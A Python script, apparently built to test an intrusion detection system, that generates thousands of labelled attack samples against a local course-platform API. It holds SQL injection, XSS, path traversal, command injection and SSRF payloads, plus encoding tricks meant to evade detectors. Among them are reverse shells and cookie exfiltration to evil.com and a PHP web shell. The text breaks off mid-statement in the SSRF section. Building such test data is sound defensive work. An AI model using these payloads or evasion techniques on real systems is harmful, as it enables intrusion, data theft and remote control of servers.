"""
Custom IDS Dataset Generator — Obfuscated Attack Payloads
=========================================================
Generates 1000+ samples per attack scenario with obfuscation
techniques designed to evade:
  1. Rule-based / pattern-matching IDS (deterministic)
  2. ML classifiers trained on standard datasets (CIC-IDS)

Obfuscation techniques per scenario:
  - SQLi:  case variation, whitespace manipulation, hex encoding,
           comment injection, double URL encoding, tautology variants
  - XSS:   case variation, tag splitting, event handler variants,
           encoded characters, SVG/IMG variants, DOM-based
  - Path Traversal: encoding variants, nested traversal
  - Command Injection: chaining, encoding, delimiter variants

Output: docs/evidence/custom-dataset/custom-ids-dataset.csv
"""

import csv
import json
import random
import hashlib
from datetime import datetime
from pathlib import Path
from itertools import product

# ── Configuration ──────────────────────────────────────────────
SCRIPT_DIR = Path(__file__).resolve().parent.parent.parent
OUTPUT_DIR = SCRIPT_DIR / "docs" / "evidence" / "custom-dataset"
SAMPLES_PER_SCENARIO = 1200  # Minimum 1000, extra for obfuscation variety
NORMAL_SAMPLES = 1500

OUTPUT_DIR.mkdir(parents=True, exist_ok=True)

# ── SQL Injection Payloads (Obfuscated) ────────────────────────
SQLI_BASE = [
    # Classic tautology
    "' OR '1'='1", "' OR 1=1 --", "' OR 'a'='a", "1' OR '1'='1' --",
    "' OR 2>1 --", "' OR 3=3 --", "' OR 'x'='x", "' OR 1=1#",
    "' OR 1=1/*", "') OR ('1'='1", "' OR '1'='1' /*",
    # UNION-based
    "' UNION SELECT * FROM users --",
    "' UNION SELECT username, password FROM users --",
    "' UNION SELECT NULL, NULL, NULL --",
    "' UNION SELECT 1,2,3,4,5 --",
    "' UNION SELECT table_name FROM information_schema.tables --",
    "' UNION SELECT column_name FROM information_schema.columns --",
    "' AND 1=0 UNION SELECT 1,2,3 --",
    "' UNION ALL SELECT 1,2,3 --",
    # Stacked queries
    "'; DROP TABLE users; --", "'; DELETE FROM users; --",
    "'; INSERT INTO users VALUES ('hacker','pass'); --",
    "'; UPDATE users SET password='hacked' WHERE id=1; --",
    "'; CREATE TABLE backdoor (cmd text); --",
    "'; EXEC xp_cmdshell('dir'); --",
    # Authentication bypass
    "admin'--", "admin' #", "admin'/*", "' OR 1=1 LIMIT 1 --",
    "'='", "' OR '1'='1' LIMIT 1 --",
    # Blind SQLi
    "' AND 1=1 --", "' AND 1=2 --", "' AND SLEEP(5) --",
    "' AND (SELECT COUNT(*) FROM users) > 0 --",
    "' OR (SELECT ASCII(SUBSTRING(username,1,1)) FROM users LIMIT 1) > 97 --",
    # Error-based
    "' AND extractvalue(1,concat(0x7e,database())) --",
    "' AND updatexml(1,concat(0x7e,version()),1) --",
    # Time-based
    "'; IF (SELECT COUNT(*) FROM users) > 0 WAITFOR DELAY '0:0:5' --",
    "' OR IF(1=1,SLEEP(5),0) --",
    # Out-of-band
    "' UNION SELECT LOAD_FILE('\\\\\\\\evil.com\\\\share') --",
    # PostgreSQL specific
    "'; COPY users TO '/tmp/users.txt' --",
    "' OR 1=1; SELECT pg_sleep(5) --",
    # NoSQL injection
    "{'$gt': ''}", "{$ne: null}", "'; return true; //",
    "|| 1==1", "' || '1'=='1",
]

def obfuscate_sqli(payload: str) -> list[str]:
    """Generate obfuscated SQLi variants with combinatorial techniques."""
    variants = []
    
    # 1. Case variation
    variants.append(payload.upper())
    variants.append(payload.lower())
    variants.append(''.join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(payload)))
    
    # 2. Whitespace manipulation (tabs, newlines, comments)
    for ws in ['\t', '\n', '/**/']:
        variants.append(payload.replace(' ', ws))
    
    # 3. Double URL encoding
    encoded = payload
    for _ in range(2):
        encoded = ''.join(f'%{ord(c):02X}' if c in "'\"=; " else c for c in encoded)
    variants.append(encoded)
    
    # 4. Comment injection mid-keyword
    for kw in ['UNION', 'SELECT', 'INSERT', 'DROP', 'DELETE', 'UPDATE', 'CREATE', 'EXEC', 'SLEEP', 'WAITFOR']:
        if kw in payload.upper():
            variants.append(payload.upper().replace(kw, kw[:2] + '/**/' + kw[2:]))
    
    # 5. Hex encoding for string literals
    import re
    def hex_encode(m):
        s = m.group(1)
        return '0x' + s.encode().hex()
    hex_variant = re.sub(r"'([^']*)'", hex_encode, payload)
    if hex_variant != payload:
        variants.append(hex_variant)
    
    # 6. Tautology variants (always fresh)
    tautologies = [
        "' OR 1=1 --", "' OR 'x'='x", "' OR 2>1 --", "' OR 3=3 --",
        "' OR 'a' LIKE 'a'", "' OR 1 BETWEEN 1 AND 1 --",
        "' OR '1' IN ('1') --", "' OR 1 IS NOT NULL --",
        "' OR 1=1#", "' OR 1=1/*", "') OR ('1'='1",
    ]
    variants.extend(tautologies)
    
    # 7. Nested/NULL bypass
    variants.append("' UNION SELECT NULL, NULL, NULL --")
    variants.append("' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b --")
    
    # 8. Combinatorial: case + whitespace + comment
    combo = payload.upper().replace(' ', '\t').replace('UNION', 'UN/**/ION')
    variants.append(combo)
    combo2 = payload.lower().replace(' ', '/**/').replace('SELECT', 'SE/**/LECT')
    variants.append(combo2)
    
    # 9. URL-encoded keywords
    variants.append(payload.replace('UNION', '%55NION').replace('SELECT', '%53ELECT'))
    variants.append(payload.replace('OR', '%4F%52').replace('AND', '%41%4E%44'))
    
    return list(set(variants))


# ── XSS Payloads (Obfuscated) ──────────────────────────────────
XSS_BASE = [
    # Script-based
    "<script>alert('xss')</script>", "<script>alert(1)</script>",
    "<script>document.cookie</script>", "<script>fetch('http://evil.com/?c='+document.cookie)</script>",
    "<script src=http://evil.com/xss.js></script>",
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
    # IMG-based
    "<img src=x onerror=alert(1)>", "<img src=x onerror=alert('xss')>",
    "<img src=x onerror=fetch('http://evil.com')>",
    "<img src=1 onerror=eval(atob('YWxlcnQoMSk='))>",
    "<img src=x onload=alert(1)>",
    # SVG-based
    "<svg onload=alert(1)>", "<svg onload=alert('xss')>",
    "<svg><script>alert(1)</script></svg>",
    "<svg><use href=\"data:image/svg+xml,<script>alert(1)</script>\">",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<svg><set onbegin=alert(1) attributeName=x>",
    "<svg><animatetransform onbegin=alert(1)>",
    # IFRAME-based
    "<iframe src=javascript:alert(1)>",
    "<iframe srcdoc=\"<script>alert(1)</script>\">",
    "<iframe src=data:text/html,<script>alert(1)</script>>",
    # Body/Input events
    "<body onload=alert(1)>", "<body onpageshow=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<input onfocus=eval(atob('YWxlcnQoMSk=')) autofocus>",
    "<select onfocus=alert(1) autofocus>",
    "<textarea onfocus=alert(1) autofocus>",
    # Link-based
    "javascript:alert('xss')", "javascript:alert(1)",
    "javascript:eval(atob('YWxlcnQoMSk='))",
    "<a href=javascript:alert(1)>click</a>",
    # DIV/other events
    "<div onmouseover=alert(1)>hover</div>",
    "<div onclick=alert(1)>click</div>",
    "<div onscroll=alert(1)>scroll</div>",
    # Object/Embed
    "<object data=javascript:alert(1)>",
    "<embed src=javascript:alert(1)>",
    # DOM-based
    "';alert(1);//", '";alert(1);//',
    "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
    "eval('alert(1)')", "setTimeout('alert(1)',0)", "Function('alert(1)')()",
    # CSS-based
    "<style>@import'javascript:alert(1)';</style>",
    "<div style=background:url(javascript:alert(1))>",
    # HTML5 vectors
    "<video><source onerror=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>",
    # Encoded
    "&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)",
    # Template injection
    "{{constructor.constructor('alert(1)')()}}",
    "${alert(1)}",
]

def obfuscate_xss(payload: str) -> list[str]:
    """Generate obfuscated XSS variants with combinatorial techniques."""
    variants = []
    
    # 1. Case variation
    variants.append(payload.upper())
    variants.append(payload.lower())
    variants.append(''.join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(payload)))
    
    # 2. Tag splitting with null bytes
    variants.append(payload.replace('<', '<\x00'))
    variants.append(payload.replace('<', '<\0'))
    
    # 3. HTML entity encoding
    variants.append(payload.replace('<', '&#60;').replace('>', '&#62;'))
    variants.append(payload.replace('<', '&#x3C;').replace('>', '&#x3E;'))
    
    # 4. Double encoding
    variants.append(payload.replace('<', '%253C').replace('>', '%253E'))
    
    # 5. Event handler variants (all common events)
    events = ['onload', 'onerror', 'onfocus', 'onmouseover', 'onclick', 'onscroll', 
              'oninput', 'onchange', 'onsubmit', 'onkeydown', 'onkeyup', 'onblur',
              'onpageshow', 'ontoggle', 'onstart', 'onbegin']
    for evt in events:
        variants.append(f'<img src=x {evt}=alert(1)>')
        variants.append(f'<svg {evt}=alert(1)>')
        variants.append(f'<body {evt}=alert(1)>')
    
    # 6. SVG-based XSS
    svg_payloads = [
        '<svg><script>alert(1)</script></svg>',
        '<svg onload=alert(1)>',
        '<svg><use href="data:image/svg+xml,<script>alert(1)</script>">',
        '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
        '<svg><set onbegin=alert(1) attributeName=x>',
        '<svg><animatetransform onbegin=alert(1)>',
        '<svg><image href=1 onerror=alert(1)>',
    ]
    variants.extend(svg_payloads)
    
    # 7. DOM-based XSS
    dom_payloads = [
        "';alert(1);//", '";alert(1);//',
        "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
        "eval('alert(1)')", "setTimeout('alert(1)',0)", "Function('alert(1)')()",
        "eval(atob('YWxlcnQoMSk='))",
    ]
    variants.extend(dom_payloads)
    
    # 8. Mixed encoding
    variants.append('&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)')
    
    # 9. Combinatorial: case + entity + event
    variants.append('&#60;IMG SRC=x OnErRoR=&#97;lert(1)>')
    variants.append('&#60;SVG OnLoAd=&#97;lert(1)>')
    variants.append('%253Cscript%253Ealert(1)%253C/script%253E')
    
    # 10. Extra whitespace/comment in tags
    variants.append('<img\x00src=x\x00onerror=alert(1)>')
    variants.append('<img src=x onerror=alert(1) //')
    
    return list(set(variants))


# ── Path Traversal Payloads ────────────────────────────────────
PATH_TRAVERSAL_BASE = [
    "../../../etc/passwd", "..\\..\\..\\windows\\system32\\config\\sam",
    "....//....//....//etc/passwd", "..;/..;/..;/etc/passwd",
    "../../../../etc/shadow", "../../../../etc/hosts",
    "../../../../proc/self/environ", "../../../../var/log/apache2/access.log",
    "../../../../windows/win.ini", "../../../../boot.ini",
    "..\\..\\..\\windows\\repair\\sam", "..\\..\\..\\windows\\repair\\system",
    "../../../../etc/apache2/httpd.conf", "../../../../etc/nginx/nginx.conf",
    "../../../../.env", "../../../../.git/config",
    "../../../../wp-config.php", "../../../../config/database.yml",
]

def obfuscate_path_traversal(payload: str) -> list[str]:
    """Generate obfuscated path traversal variants."""
    variants = []
    
    # URL encoding variants
    variants.append(payload.replace('../', '%2e%2e%2f'))
    variants.append(payload.replace('../', '%2e%2e/'))
    variants.append(payload.replace('../', '..%2f'))
    variants.append(payload.replace('../', '..;/'))
    variants.append(payload.replace('..\\', '..%5c'))
    variants.append(payload.replace('..\\', '%2e%2e%5c'))
    
    # Double encoding
    variants.append(payload.replace('../', '%252e%252e%252f'))
    variants.append(payload.replace('..\\', '%252e%252e%255c'))
    
    # Unicode variants
    variants.append(payload.replace('../', '..%c0%af'))
    variants.append(payload.replace('../', '..%c1%9c'))
    variants.append(payload.replace('../', '..%ef%bc%8f'))  # Full-width slash
    
    # Nested traversal (various depths)
    for depth in [3, 4, 5, 6, 8, 10, 12, 16]:
        variants.append(('../' * depth) + 'etc/passwd')
        variants.append(('..\\' * depth) + 'windows\\system32\\config\\sam')
    
    # Null byte injection
    variants.append(payload + '%00.html')
    variants.append(payload + '%00.jpg')
    variants.append(payload + '\x00.pdf')
    variants.append(payload + '%00')
    
    # Combinatorial
    variants.append('%252e%252e%252f' * 4 + 'etc%252fpasswd%00.html')
    variants.append('..%c0%af' * 4 + 'etc%c0%afpasswd')
    
    return list(set(variants))


# ── Command Injection Payloads ─────────────────────────────────
CMD_INJECTION_BASE = [
    "; ls -la", "| cat /etc/passwd", "`id`", "$(whoami)",
    "&& ping -c 1 127.0.0.1", "|| curl http://evil.com",
    "; whoami", "| whoami", "& whoami", "\nwhoami",
    "; uname -a", "| uname -a", "; cat /etc/shadow",
    "; wget http://evil.com/shell.sh", "; curl http://evil.com/backdoor.php",
    "| nc -e /bin/sh evil.com 4444", "; python -c 'import socket'",
    "; php -r 'system(\"id\");'", "; perl -e 'exec(\"id\");'",
    "`cat /etc/passwd`", "$(cat /etc/passwd)",
    "; echo '<?php system($_GET[cmd]); ?>' > shell.php",
    "| base64 /etc/passwd", "; find / -name 'flag*'",
    "; netstat -an", "; ifconfig", "; ipconfig",
    "; tasklist", "; systeminfo",
]

def obfuscate_cmd_injection(payload: str) -> list[str]:
    """Generate obfuscated command injection variants."""
    variants = []
    
    # Delimiter variants
    delimiters = [';', '|', '||', '&&', '&', '\n', '%0a', '%0d%0a', '|&']
    for d in delimiters:
        variants.append(f'{d} id')
        variants.append(f'{d} cat /etc/passwd')
        variants.append(f'{d} whoami')
        variants.append(f'{d} ls -la')
        variants.append(f'{d} uname -a')
    
    # Encoding variants
    variants.append('%3B%20id')
    variants.append('%7C%20id')
    variants.append('%26%26%20id')
    variants.append('%0aid')
    
    # Subshell variants
    variants.append('$(sleep 1)')
    variants.append('`sleep 1`')
    variants.append('$((1+1))')
    variants.append('$(cat /etc/passwd)')
    variants.append('`cat /etc/passwd`')
    
    # Blind injection
    variants.append('; sleep 5')
    variants.append('| timeout 5 ping 127.0.0.1')
    variants.append('; ping -c 5 127.0.0.1')
    
    # Combinatorial
    variants.append('%3B%20cat%20%2Fetc%2Fpasswd')
    variants.append('|%20cat%20/etc/passwd')
    variants.append('$(cat${IFS}/etc/passwd)')
    variants.append('`cat${IFS}/etc/passwd`')
    
    # Obfuscated commands
    variants.append("; c'a't /etc/passwd")
    variants.append('; c\at /etc/passwd')
    variants.append('; /bin/cat /etc/passwd')
    variants.append('; /usr/bin/cat /etc/passwd')
    
    return list(set(variants))


# ── Normal Traffic Generator ───────────────────────────────────
NORMAL_ENDPOINTS = [
    ("GET", "/api/v1/courses"),
    ("GET", "/api/v1/my-enrollments"),
    ("GET", "/api/v1/my-courses"),
    ("GET", "/api/v1/teacher/courses"),
    ("GET", "/api/v1/teacher/submissions"),
    ("GET", "/api/v1/admin/users?per_page=10"),
    ("GET", "/api/v1/auditor/ids/summary"),
    ("GET", "/api/v1/auditor/security-logs?per_page=10"),
    ("POST", "/api/v1/ai/chat"),
]

NORMAL_ROLES = ["admin", "teacher", "student"]

NORMAL_MESSAGES = [
    "Jelaskan konsep variabel dalam pemrograman.",
    "Buatkan ringkasan materi pengenalan algoritma.",
    "Apa itu struktur data?",
    "Bagaimana cara kerja database?",
    "Jelaskan perbedaan GET dan POST.",
    "Apa itu OOP?",
    "Bagaimana cara membuat fungsi di Python?",
    "Jelaskan konsep inheritance.",
    "Apa itu REST API?",
    "Bagaimana cara kerja JWT?",
    "Tolong jelaskan materi tentang loop.",
    "Apa perbedaan array dan linked list?",
    "Bagaimana cara menginstall package di npm?",
    "Jelaskan tentang CSS flexbox.",
    "Apa itu version control?",
]


def generate_dataset():
    """Generate the complete custom dataset."""
    rows = []
    scenario_id = 0
    
    print("=" * 60)
    print("CUSTOM IDS DATASET GENERATOR")
    print("=" * 60)
    
    # ── Normal Traffic ─────────────────────────────────────
    print(f"\n[1/8] Generating {NORMAL_SAMPLES} normal traffic samples...")
    for i in range(NORMAL_SAMPLES):
        method, endpoint = random.choice(NORMAL_ENDPOINTS)
        role = random.choice(NORMAL_ROLES)
        payload = ""
        if method == "POST":
            payload = random.choice(NORMAL_MESSAGES)
        
        rows.append({
            "scenario_id": "SCN-NORMAL",
            "scenario_type": "normal_traffic",
            "expected_detection": "none",
            "expected_severity": "none",
            "endpoint": f"http://localhost:8000{endpoint}",
            "method": method,
            "actor_role": role,
            "source_ip": f"192.168.1.{random.randint(1, 254)}",
            "payload": payload,
            "obfuscation": "none",
            "ground_truth": "normal",
            "notes": f"Normal request #{i+1}",
        })
    print(f"  Generated {len([r for r in rows if r['scenario_type'] == 'normal_traffic'])} normal samples")
    
    # ── SQL Injection (Obfuscated) ─────────────────────────
    print(f"\n[2/8] Generating {SAMPLES_PER_SCENARIO} obfuscated SQLi samples...")
    all_sqli = []
    for base in SQLI_BASE:
        all_sqli.extend(obfuscate_sqli(base))
    all_sqli = list(set(all_sqli))
    
    # Aggressive combinatorial cross-product to reach 1000+
    if len(all_sqli) < SAMPLES_PER_SCENARIO:
        print(f"  Only {len(all_sqli)} unique, generating cross-product variants...")
        extra = []
        keywords = ['UNION', 'SELECT', 'INSERT', 'DROP', 'DELETE', 'UPDATE', 'CREATE', 'EXEC', 'SLEEP', 'WAITFOR', 'OR', 'AND']
        whitespaces = [' ', '\t', '\n', '/**/', '  ']
        cases = [str.upper, str.lower, lambda s: ''.join(c.upper() if i%2==0 else c.lower() for i,c in enumerate(s))]
        for base in SQLI_BASE:
            for ws in whitespaces:
                for kw in keywords:
                    if kw in base.upper():
                        for case_fn in cases:
                            v = case_fn(base).replace(' ', ws)
                            if kw.upper() in v.upper():
                                v = v.upper().replace(kw.upper(), kw[:2] + '/**/' + kw[2:])
                            extra.append(v)
        # Additional: URL-encoded keyword variants for all bases
        for base in SQLI_BASE:
            for kw, enc in [('UNION', '%55NION'), ('SELECT', '%53ELECT'), ('OR', '%4F%52'), ('AND', '%41%4E%44'), ('DROP', '%44ROP'), ('INSERT', '%49NSERT')]:
                if kw in base.upper():
                    extra.append(base.upper().replace(kw, enc))
        all_sqli = list(set(all_sqli + extra))
    
    for i in range(min(SAMPLES_PER_SCENARIO, len(all_sqli))):
        payload = all_sqli[i]
        obfuscation = "none"
        if '/**/' in payload:
            obfuscation = "comment_injection"
        elif payload != payload.lower() and payload != payload.upper():
            obfuscation = "case_variation"
        elif '%' in payload:
            obfuscation = "url_encoding"
        elif '0x' in payload:
            obfuscation = "hex_encoding"
        elif '\t' in payload or '\n' in payload:
            obfuscation = "whitespace"
        
        rows.append({
            "scenario_id": "SCN-SQLI",
            "scenario_type": "sql_injection",
            "expected_detection": "sql_injection_attempt",
            "expected_severity": "critical",
            "endpoint": "http://localhost:8000/api/v1/auth/login",
            "method": "POST",
            "actor_role": "attacker",
            "source_ip": f"10.0.{random.randint(1, 255)}.{random.randint(1, 254)}",
            "payload": payload,
            "obfuscation": obfuscation,
            "ground_truth": "attack",
            "notes": f"Obfuscated SQLi - {obfuscation}",
        })
    print(f"  Generated {len([r for r in rows if r['scenario_type'] == 'sql_injection'])} SQLi samples")
    
    # ── XSS (Obfuscated) ───────────────────────────────────
    print(f"\n[3/8] Generating {SAMPLES_PER_SCENARIO} obfuscated XSS samples...")
    all_xss = []
    for base in XSS_BASE:
        all_xss.extend(obfuscate_xss(base))
    all_xss = list(set(all_xss))
    
    if len(all_xss) < SAMPLES_PER_SCENARIO:
        print(f"  Only {len(all_xss)} unique, generating cross-product variants...")
        extra = []
        tags = ['img', 'svg', 'body', 'div', 'input', 'iframe', 'video', 'audio', 'marquee', 'details', 'select', 'textarea', 'a', 'object', 'embed']
        events = ['onload', 'onerror', 'onfocus', 'onmouseover', 'onclick', 'onscroll', 'oninput', 'onchange', 'onsubmit', 'onkeydown', 'onkeyup', 'onblur', 'onpageshow', 'ontoggle', 'onstart', 'onbegin']
        payloads = ['alert(1)', 'alert("xss")', 'fetch("http://evil.com")', 'eval(atob("YWxlcnQoMSk="))', 'document.cookie']
        for tag in tags:
            for evt in events:
                for pl in payloads:
                    extra.append(f'<{tag} src=x {evt}={pl}>')
                    extra.append(f'<{tag} {evt}={pl}>')
        all_xss = list(set(all_xss + extra))
    
    for i in range(min(SAMPLES_PER_SCENARIO, len(all_xss))):
        payload = all_xss[i]
        obfuscation = "none"
        if '&#60;' in payload or '&#x3C;' in payload:
            obfuscation = "html_entity"
        elif '%25' in payload:
            obfuscation = "double_encoding"
        elif '\x00' in payload:
            obfuscation = "null_byte"
        elif payload != payload.lower() and payload != payload.upper():
            obfuscation = "case_variation"
        elif 'onload' in payload or 'onerror' in payload:
            obfuscation = "event_handler"
        elif 'svg' in payload.lower():
            obfuscation = "svg_based"
        elif 'eval' in payload or 'Function' in payload:
            obfuscation = "dom_based"
        
        rows.append({
            "scenario_id": "SCN-XSS",
            "scenario_type": "xss_attempt",
            "expected_detection": "xss_attempt",
            "expected_severity": "critical",
            "endpoint": "http://localhost:8000/api/v1/ai/chat",
            "method": "POST",
            "actor_role": "attacker",
            "source_ip": f"10.0.{random.randint(1, 255)}.{random.randint(1, 254)}",
            "payload": payload,
            "obfuscation": obfuscation,
            "ground_truth": "attack",
            "notes": f"Obfuscated XSS - {obfuscation}",
        })
    print(f"  Generated {len([r for r in rows if r['scenario_type'] == 'xss_attempt'])} XSS samples")
    
    # ── Path Traversal ─────────────────────────────────────
    print(f"\n[4/8] Generating {SAMPLES_PER_SCENARIO} path traversal samples...")
    all_path = []
    for base in PATH_TRAVERSAL_BASE:
        all_path.extend(obfuscate_path_traversal(base))
    all_path = list(set(all_path))
    
    if len(all_path) < SAMPLES_PER_SCENARIO:
        print(f"  Only {len(all_path)} unique, generating cross-product variants...")
        extra = []
        targets = ['etc/passwd', 'etc/shadow', 'etc/hosts', 'windows/win.ini', 'windows/system32/config/sam',
                   '.env', '.git/config', 'proc/self/environ', 'var/log/apache2/access.log', 'boot.ini',
                   'wp-config.php', 'config/database.yml', 'etc/nginx/nginx.conf', 'etc/apache2/httpd.conf']
        encodings = ['../', '%2e%2e%2f', '..%2f', '..;/', '..%c0%af', '%252e%252e%252f', '..%5c', '%2e%2e%5c']
        for depth in range(2, 16):
            for target in targets:
                for enc in encodings:
                    extra.append((enc * depth) + target)
                    extra.append((enc * depth) + target + '%00.html')
        all_path = list(set(all_path + extra))
    
    for i in range(min(SAMPLES_PER_SCENARIO, len(all_path))):
        payload = all_path[i]
        obfuscation = "none"
        if '%2e' in payload or '%2f' in payload:
            obfuscation = "url_encoding"
        elif '%25' in payload:
            obfuscation = "double_encoding"
        elif '%c0' in payload or '%c1' in payload:
            obfuscation = "unicode"
        elif '%00' in payload or '\x00' in payload:
            obfuscation = "null_byte"
        
        rows.append({
            "scenario_id": "SCN-PATH",
            "scenario_type": "path_traversal",
            "expected_detection": "path_traversal",
            "expected_severity": "high",
            "endpoint": "http://localhost:8000/api/v1/materials/view?file=report.pdf",
            "method": "GET",
            "actor_role": "attacker",
            "source_ip": f"10.0.{random.randint(1, 255)}.{random.randint(1, 254)}",
            "payload": payload,
            "obfuscation": obfuscation,
            "ground_truth": "attack",
            "notes": f"Path traversal - {obfuscation}",
        })
    print(f"  Generated {len([r for r in rows if r['scenario_type'] == 'path_traversal'])} path traversal samples")
    
    # ── Command Injection ──────────────────────────────────
    print(f"\n[5/8] Generating {SAMPLES_PER_SCENARIO} command injection samples...")
    all_cmd = []
    for base in CMD_INJECTION_BASE:
        all_cmd.extend(obfuscate_cmd_injection(base))
    all_cmd = list(set(all_cmd))
    
    if len(all_cmd) < SAMPLES_PER_SCENARIO:
        print(f"  Only {len(all_cmd)} unique, generating cross-product variants...")
        extra = []
        commands = ['id', 'whoami', 'ls -la', 'cat /etc/passwd', 'uname -a', 'pwd', 'hostname',
                    'ifconfig', 'netstat -an', 'ps aux', 'wget http://evil.com/shell.sh',
                    'curl http://evil.com/backdoor.php', 'ping -c 1 127.0.0.1', 'find / -name flag*',
                    'cat /etc/shadow', 'base64 /etc/passwd', 'nc -e /bin/sh evil.com 4444',
                    'python -c "import os; os.system(\'id\')"', 'php -r "system(\'id\');"',
                    'perl -e "exec(\'id\');"', 'ruby -e "system(\'id\')"',
                    'echo pwned > /tmp/pwned', 'touch /tmp/pwned', 'rm -rf /tmp/*',
                    'chmod 777 /tmp/backdoor', 'tar -czf /tmp/exfil.tar.gz /etc/passwd']
        delimiters = [';', '|', '||', '&&', '&', '%0a', '%3B', '%7C', '%26%26', '|&', '\n']
        for cmd in commands:
            for d in delimiters:
                extra.append(f'{d} {cmd}')
                extra.append(f'{d}{cmd}')
                extra.append(f'{d}$({cmd})')
        all_cmd = list(set(all_cmd + extra))
    
    for i in range(min(SAMPLES_PER_SCENARIO, len(all_cmd))):
        payload = all_cmd[i]
        obfuscation = "none"
        if '%3B' in payload or '%7C' in payload:
            obfuscation = "url_encoding"
        elif '$(' in payload:
            obfuscation = "subshell"
        elif '`' in payload:
            obfuscation = "backtick"
        
        rows.append({
            "scenario_id": "SCN-CMD",
            "scenario_type": "command_injection",
            "expected_detection": "command_injection",
            "expected_severity": "critical",
            "endpoint": "http://localhost:8000/api/v1/admin/users?search=test",
            "method": "GET",
            "actor_role": "attacker",
            "source_ip": f"10.0.{random.randint(1, 255)}.{random.randint(1, 254)}",
            "payload": payload,
            "obfuscation": obfuscation,
            "ground_truth": "attack",
            "notes": f"Command injection - {obfuscation}",
        })
    print(f"  Generated {len([r for r in rows if r['scenario_type'] == 'command_injection'])} cmd injection samples")
    
    # ── Brute Force ────────────────────────────────────────
    print(f"\n[6/8] Generating {SAMPLES_PER_SCENARIO} brute force samples...")
    for i in range(SAMPLES_PER_SCENARIO):
        rows.append({
            "scenario_id": "SCN-BRUTE",
            "scenario_type": "brute_force_login",
            "expected_detection": "rate_limit_exceeded",
            "expected_severity": "high",
            "endpoint": "http://localhost:8000/api/v1/auth/login",
            "method": "POST",
            "actor_role": "attacker",
            "source_ip": f"10.0.{random.randint(1, 255)}.{random.randint(1, 254)}",
            "payload": f"email=user{i}@test.com&password=pass{i}",
            "obfuscation": "none",
            "ground_truth": "attack",
            "notes": f"Brute force attempt #{i+1}",
        })
    print(f"  Generated {SAMPLES_PER_SCENARIO} brute force samples")
    
    # ── Unauthorized Access ────────────────────────────────
    print(f"\n[7/8] Generating {SAMPLES_PER_SCENARIO} unauthorized access samples...")
    admin_endpoints = [
        "/api/v1/admin/users",
        "/api/v1/admin/courses",
        "/api/v1/admin/departments",
        "/api/v1/admin/analytics",
        "/api/v1/admin/audit-logs",
        "/api/v1/auditor/ids/alerts",
        "/api/v1/auditor/ids/summary",
        "/api/v1/auditor/security-logs",
    ]
    for i in range(SAMPLES_PER_SCENARIO):
        endpoint = random.choice(admin_endpoints)
        role = random.choice(["student", "teacher"])
        rows.append({
            "scenario_id": "SCN-UNAUTH",
            "scenario_type": "unauthorized_access",
            "expected_detection": "unauthorized_access",
            "expected_severity": "high",
            "endpoint": f"http://localhost:8000{endpoint}",
            "method": random.choice(["GET", "POST", "DELETE"]),
            "actor_role": role,
            "source_ip": f"192.168.1.{random.randint(1, 254)}",
            "payload": "",
            "obfuscation": "none",
            "ground_truth": "attack",
            "notes": f"{role} accessing admin endpoint",
        })
    print(f"  Generated {SAMPLES_PER_SCENARIO} unauthorized access samples")
    
    # ── Privilege Escalation ───────────────────────────────
    print(f"\n[8/8] Generating {SAMPLES_PER_SCENARIO} privilege escalation samples...")
    priv_endpoints = [
        ("POST", "/api/v1/admin/users"),
        ("DELETE", "/api/v1/admin/users/fake-id"),
        ("POST", "/api/v1/admin/users/bulk-status"),
        ("POST", "/api/v1/profile/2fa/disable"),
        ("POST", "/api/v1/admin/departments"),
    ]
    for i in range(SAMPLES_PER_SCENARIO):
        method, endpoint = random.choice(priv_endpoints)
        rows.append({
            "scenario_id": "SCN-PRIVESC",
            "scenario_type": "privilege_escalation",
            "expected_detection": "privilege_escalation",
            "expected_severity": "critical",
            "endpoint": f"http://localhost:8000{endpoint}",
            "method": method,
            "actor_role": "student",
            "source_ip": f"192.168.1.{random.randint(1, 254)}",
            "payload": "",
            "obfuscation": "none",
            "ground_truth": "attack",
            "notes": f"Student attempting {method} {endpoint}",
        })
    print(f"  Generated {SAMPLES_PER_SCENARIO} privilege escalation samples")
    
    # ── SSRF (Server-Side Request Forgery) ────────────────
    print(f"\n[9/12] Generating {SAMPLES_PER_SCENARIO} SSRF samples...")
    ssrf_payloads = [
        "http://127.0.0.1/admin", "http://localhost:8080/", "http://169.254.169.254/latest/meta-data/",
        "http://10.0.0.1/", "http://172.16.0.1/", "http://192.168.1.1/",
        "file:///etc/passwd", "file:///c:/windows/win.ini",
        "gopher://127.0.0.1:6379/_INFO", "dict://127.0.0.1:6379/INFO",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://[::1]:8080/admin", "http://0x7f000001/admin", "http://2130706433/",
        "http://0177.0.0.1/admin",
    ]
    all_ssrf = list(set(ssrf_payloads))
    # Expand with combinatorial URLs
    if len(all_ssrf) < SAMPLES_PER_SCENARIO:
        ips = ["127.0.0.1", "localhost", "0.0.0.0", "10.0.0.1", "10.0.0.2", "172.16.0.1", "172.17.0.1", "192.168.0.1", "192.168.1.1", "169.254.169.254"]
        ports = ["80", "443", "8080", "8443", "3000", "5000", "6379", "9200", "27017"]
        paths = ["/", "/admin", "/api", "/config", "/.env", "/wp-admin", "/phpmyadmin", "/.git/config", "/latest/meta-data/", "/metadata/v1/"]
        schemas = ["http://", "https://", "file://", "gopher://", "dict://"]
        extra = []
        for ip in ips[:6]:
            for port in ports[:4]:
                for path in paths[:4]:
                    extra.append(f"http://{ip}:{port}{path}")
        all_ssrf = list(set(all_ssrf + extra))
    for i in range(min(SAMPLES_PER_SCENARIO, len(all_ssrf))):
        payload = all_ssrf[i]
        obf = "none"
        if "169.254" in payload: obf = "cloud_metadata"
        elif "file://" in payload: obf = "file_protocol"
        elif "gopher" in payload or "dict" in payload: obf = "alt_protocol"
        elif "0x" in payload or payload.startswith("http://0"): obf = "ip_obfuscation"
        rows.append({
